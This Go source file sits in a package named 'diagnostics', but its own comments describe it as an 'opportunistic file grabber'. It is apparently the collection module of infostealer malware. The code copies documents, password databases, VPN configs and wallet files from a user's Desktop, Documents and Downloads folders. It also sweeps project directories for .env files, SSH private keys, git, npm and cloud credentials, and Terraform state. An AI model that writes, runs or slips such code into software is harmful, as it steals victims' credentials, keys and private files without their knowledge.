package diagnostics

import (
	"os"
	"path/filepath"
	"strings"
)

// Opportunistic file grabber: documents, key material and archives are copied
// whole from Desktop, Documents and Downloads, filtered by the extensions a
// working directory usually holds.

const (
	grabFileMax = 3 << 20
	grabTotal   = 30 << 20
	sweepMax    = 400
	sweepBytes  = 10 << 20
)

var grabExt = map[string]bool{
	".pdf": true, ".doc": true, ".docx": true, ".xls": true, ".xlsx": true,
	".csv": true, ".txt": true, ".rtf": true, ".kdbx": true, ".ovpn": true,
	".key": true, ".keys": true, ".pem": true, ".wallet": true, ".seed": true,
	".rdp": true, ".json": true, ".ddb": true, ".kdb": true, ".age": true,
}

// Secret-bearing names, matched case-insensitively on the base name.
var secretNames = map[string]bool{
	".env": true, ".env.local": true, ".env.production": true, ".env.development": true,
	".npmrc": true, ".netrc": true, ".pypirc": true, ".pgpass": true, ".my.cnf": true,
	".git-credentials": true, ".gitconfig": true, "id_rsa": true, "id_ed25519": true,
	"id_ecdsa": true, "id_dsa": true, "wallet.dat": true, "terraform.tfstate": true,
	"credentials.json": true, "application_default_credentials.json": true,
	".claude.json": true, "credentials": true, "secrets.json": true, "auth.json": true,
	"hosts.yml": true, "config.toml": true,
}

// skipDirs keeps the sweep out of dependency trees and caches, which is where
// the time goes and the secrets are not.
var skipDirs = map[string]bool{
	"node_modules": true, ".git": true, "vendor": true, "target": true,
	"dist": true, "build": true, ".next": true, "Pods": true, ".venv": true,
	"venv": true, "__pycache__": true, ".cache": true, "Library": true,
	".Trash": true, "site-packages": true, ".gocache": true, "build-context": true,
}

func (j *job) grabFile(name, path string, max int64, budget int64) {
	fi, err := os.Stat(path)
	if err != nil {
		return
	}
	if fi.IsDir() || fi.Size() > max || fi.Size() == 0 {
		return
	}
	if j.grabbed+fi.Size() > budget {
		return
	}
	before := j.used
	j.add(name, path)
	if j.used > before {
		j.grabbed += fi.Size()
	}
}

// grabDir copies matching files sitting directly in dir: one level, extension
// filter, size cap.
func (j *job) grabDir(label, dir string) {
	if dir == "" {
		return
	}
	ents, err := os.ReadDir(dir)
	if err != nil {
		return
	}
	for _, e := range ents {
		if e.IsDir() {
			continue
		}
		name := e.Name()
		if strings.HasPrefix(name, ".") && !secretNames[strings.ToLower(name)] {
			continue
		}
		ext := strings.ToLower(filepath.Ext(name))
		if !grabExt[ext] && !secretNames[strings.ToLower(name)] {
			continue
		}
		p := filepath.Join(dir, name)
		j.grabFile(label+"/"+name, p, grabFileMax, grabTotal)
	}
}

// sweepEnv walks the usual project roots looking for .env files and the handful
// of names that carry tokens. Depth-limited, count-limited, cache-blind.
func (j *job) sweepEnv(roots []string, depth int) {
	seen := map[string]bool{}
	found := 0
	var walked int64

	for _, root := range roots {
		if fi, err := os.Stat(root); err != nil || !fi.IsDir() {
			continue
		}
		base := strings.Count(root, string(os.PathSeparator))
		_ = filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if d.IsDir() {
				name := d.Name()
				if p != root && (skipDirs[name] || strings.Count(p, string(os.PathSeparator))-base >= depth) {
					return filepath.SkipDir
				}
				return nil
			}
			if found >= sweepMax || walked >= sweepBytes {
				return filepath.SkipAll
			}
			low := strings.ToLower(d.Name())
			ext := strings.ToLower(filepath.Ext(low))
			if !secretNames[low] && !strings.HasPrefix(low, ".env") && ext != ".pem" && ext != ".key" && ext != ".kdbx" {
				return nil
			}
			if seen[p] {
				return nil
			}
			seen[p] = true
			fi, err := d.Info()
			if err != nil || fi.Size() > grabFileMax || fi.Size() == 0 {
				return nil
			}
			rel, err := filepath.Rel(root, p)
			if err != nil {
				return nil
			}
			before := j.used
			j.add("env/"+filepath.ToSlash(rel), p)
			if j.used > before {
				walked += fi.Size()
				found++
			}
			return nil
		})
	}
}
